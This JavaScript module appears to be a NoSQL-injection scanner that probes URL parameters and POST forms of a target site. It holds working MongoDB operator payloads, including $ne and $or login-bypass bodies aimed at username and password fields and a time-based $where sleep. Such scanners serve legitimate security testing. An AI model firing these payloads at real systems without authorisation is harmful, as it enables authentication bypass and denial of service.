const { fetchPage, makeResult, logRequest } = require('./utils');

async function scanNoSQLi(targetUrl, crawlData) {
    const results = [];
    results._requestLog = [];
    const parsed = new URL(targetUrl);
    const params = [...parsed.searchParams.entries()];
    const allKeys = new Set(params.map(([k]) => k));
    if (crawlData && crawlData.params) crawlData.params.forEach(p => allKeys.add(p));

    if (allKeys.size === 0 && (!crawlData || !crawlData.forms || crawlData.forms.length === 0)) {
        results.push(makeResult('nosqli', 'No params to test', 'info', 'Add ?param=value to test NoSQL injection.'));
        return results;
    }

    // URL parameter-based NoSQL injection payloads
    const urlPayloads = [
        // MongoDB operator injection via query string
        { suffix: '[$ne]=', n: 'MongoDB $ne operator' },
        { suffix: '[$gt]=', n: 'MongoDB $gt operator' },
        { suffix: '[$gte]=', n: 'MongoDB $gte operator' },
        { suffix: '[$lt]=999999', n: 'MongoDB $lt operator' },
        { suffix: '[$regex]=.*', n: 'MongoDB $regex operator' },
        { suffix: '[$exists]=true', n: 'MongoDB $exists' },
        { suffix: '[$in][]=admin', n: 'MongoDB $in operator' },
        { suffix: '[$nin][]=invalid', n: 'MongoDB $nin operator' },
    ];

    // JSON body payloads for POST endpoints
    const jsonPayloads = [
        { data: { '$ne': '' }, n: 'JSON $ne empty' },
        { data: { '$gt': '' }, n: 'JSON $gt empty' },
        { data: { '$regex': '.*' }, n: 'JSON $regex wildcard' },
        { data: { '$where': 'return true' }, n: 'JSON $where true' },
        { data: { '$where': 'sleep(3000)' }, n: 'JSON $where sleep', time: true },
        { data: { '$or': [{ '': '' }, { '': { '$ne': '' } }] }, n: 'JSON $or bypass' },
        { data: { '$exists': true }, n: 'JSON $exists' },
    ];

    const errorSigs = [
        /MongoError/i, /MongoDB/i, /Mongo\s/i,
        /CastError/i, /BSON/i, /ObjectId/i,
        /Cannot read propert/i, /BSONType/i,
        /E11000/i, /duplicate key/i,
        /failed to parse/i, /unknown operator/i,
        /CouchDB/i, /couchbase/i,
        /rethinkdb/i, /ArangoDB/i,
        /Cassandra/i, /DynamoDB/i
    ];

    // Get baseline
    let baseBody = '', baseLength = 0;
    try {
        const baseRes = await fetchPage(targetUrl);
        baseBody = typeof baseRes.data === 'string' ? baseRes.data : '';
        baseLength = baseBody.length;
    } catch { }

    // Test URL params with operator injection
    for (const key of allKeys) {
        for (const { suffix, n } of urlPayloads) {
            try {
                // Construct URL with MongoDB operator notation
                const testUrl = `${parsed.origin}${parsed.pathname}?${key}${suffix}`;
                const res = await fetchPage(testUrl, { timeout: 8000 });
                results._requestLog.push(logRequest('GET', testUrl, res.status, res._elapsed, `nosqli:${n}`));
                const body = typeof res.data === 'string' ? res.data : '';

                // Check for errors
                for (const errSig of errorSigs) {
                    if (errSig.test(body)) {
                        results.push(makeResult('nosqli', `NoSQLi Error: ${key} (${n})`, 'critical',
                            `NoSQL database error triggered: ${errSig.source}`,
                            { parameter: key, payload: n }));
                        break;
                    }
                }

                // Check for different response (auth bypass indicator)
                if (res.status === 200 && Math.abs(body.length - baseLength) > 100) {
                    results.push(makeResult('nosqli', `NoSQLi Response Change: ${key} (${n})`, 'high',
                        `Response size changed (${baseLength}→${body.length}) with operator injection — possible auth bypass.`,
                        { parameter: key, payload: n, origSize: baseLength, newSize: body.length }));
                }
            } catch { }
        }
    }

    // Test POST endpoints with JSON payloads
    const postEndpoints = [];
    if (crawlData && crawlData.forms) {
        crawlData.forms.filter(f => f.method === 'POST').slice(0, 5).forEach(f => postEndpoints.push(f));
    }
    if (crawlData && crawlData.endpoints) {
        crawlData.endpoints.slice(0, 5).forEach(e => postEndpoints.push({ action: e.url, inputs: [{ name: 'username' }, { name: 'password' }, { name: 'email' }] }));
    }

    for (const form of postEndpoints) {
        for (const { data: opData, n, time } of jsonPayloads) {
            try {
                // Build JSON body with NoSQL operators
                const body = {};
                const inputs = form.inputs || [];
                for (const inp of inputs) {
                    body[inp.name] = opData;
                }

                const res = await fetchPage(form.action, {
                    method: 'POST',
                    data: body,
                    headers: { 'Content-Type': 'application/json' },
                    timeout: time ? 10000 : 8000
                });
                results._requestLog.push(logRequest('POST', form.action, res.status, res._elapsed, `nosqli-json:${n}`));
                const resBody = typeof res.data === 'string' ? res.data : JSON.stringify(res.data || '');

                // Check for errors
                for (const errSig of errorSigs) {
                    if (errSig.test(resBody)) {
                        results.push(makeResult('nosqli', `NoSQLi JSON: ${form.action} (${n})`, 'critical',
                            `NoSQL error via JSON body: ${errSig.source}`,
                            { endpoint: form.action, payload: n }));
                        break;
                    }
                }

                // Time-based check
                if (time && res._elapsed > 2800) {
                    results.push(makeResult('nosqli', `Time-based NoSQLi: ${form.action}`, 'high',
                        `Response delayed ${res._elapsed}ms with $where sleep payload.`,
                        { endpoint: form.action, elapsed: res._elapsed }));
                }

                // Check for auth bypass (200 with token/redirect on login-like endpoints)
                if (res.status === 200 || res.status === 302) {
                    if (/token|jwt|session|auth|login.*success|welcome|dashboard/i.test(resBody)) {
                        results.push(makeResult('nosqli', `Auth Bypass: ${form.action} (${n})`, 'critical',
                            'NoSQL operator injection may have bypassed authentication.',
                            { endpoint: form.action, payload: n }));
                    }
                }
            } catch { }
        }
    }

    if (results.filter(r => r.severity !== 'info').length === 0) {
        results.push(makeResult('nosqli', `No NoSQL injection found`, 'info', `Tested ${urlPayloads.length + jsonPayloads.length} payloads.`));
    }
    return results;
}

module.exports = { scanNoSQLi };
